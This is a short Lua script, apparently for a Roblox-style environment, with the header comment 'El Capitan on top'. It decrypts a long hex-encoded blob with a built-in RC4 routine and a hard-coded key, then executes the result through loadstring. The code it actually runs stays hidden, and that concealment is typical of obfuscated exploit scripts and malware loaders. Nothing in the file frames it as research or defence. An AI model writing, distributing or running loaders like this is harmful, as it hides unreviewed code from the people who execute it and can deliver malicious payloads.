--[[ ⚓ El Capitan on top ]]
local k="aeffe28377eb1f1ec18b6bad547b80065587e001cf6919f8e9fe94908750bbe3"
local d="4b679fff7e866d6c5f26aa92883bb28d19b8d17b0f1625b014aded7f80c6c8ac1bbeb61c402f6e133022c6f6110c3cdeca587690887153faa17274910684cead9895c0e0bc4064b433be55f646a4d690da508a6b53f65e58412b47d8699c6196bed495bbbe7ee667e2b9627553b0f512c068ceb87ec4d13b6666ec89c0cc92f69484a2e0e51b31f99009268400314489a51bc48276046f498ff3e977d4160edee2e3429c2da4f2a96cabf6d4ae5ea1e98474b08145a22949180e6134b91b7367755c408cf2b5e057b2ba269c09e3abb523a42f5ec10df8995b2dd09b14cf20afe396f507d09213d7a5e7ea0ff745d05c3e46c6dac86109b587444f8a82afe89c8dc86b1ec93bd2cec3eec6c1c43e927c327a780e5e59691802d3d153ac7f628223e1ce7661ccb1df087bd63c76383ab6ac82c3736f0344c34e6efcd60bb6875cdd72146163e17be61617ecacbc9a32b79b55809e2bedc13ad72e6d238dfe3bdcddb7e12f4c7eea651419f8b1a3214f07546e69516b3d1d5e6a2d6f373c36e4bb53854d10e9e9e121ffdbfcd2e2e6216a699c869352fd05bfae940031390941cfcdf668853fae491a24ece7da936d0439581a8b9d913cd845aba5275675bc5eb64c061c095e784e62e29d0ff59bb29b9711153272abe729b067292975ea0f47b8fa9511"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
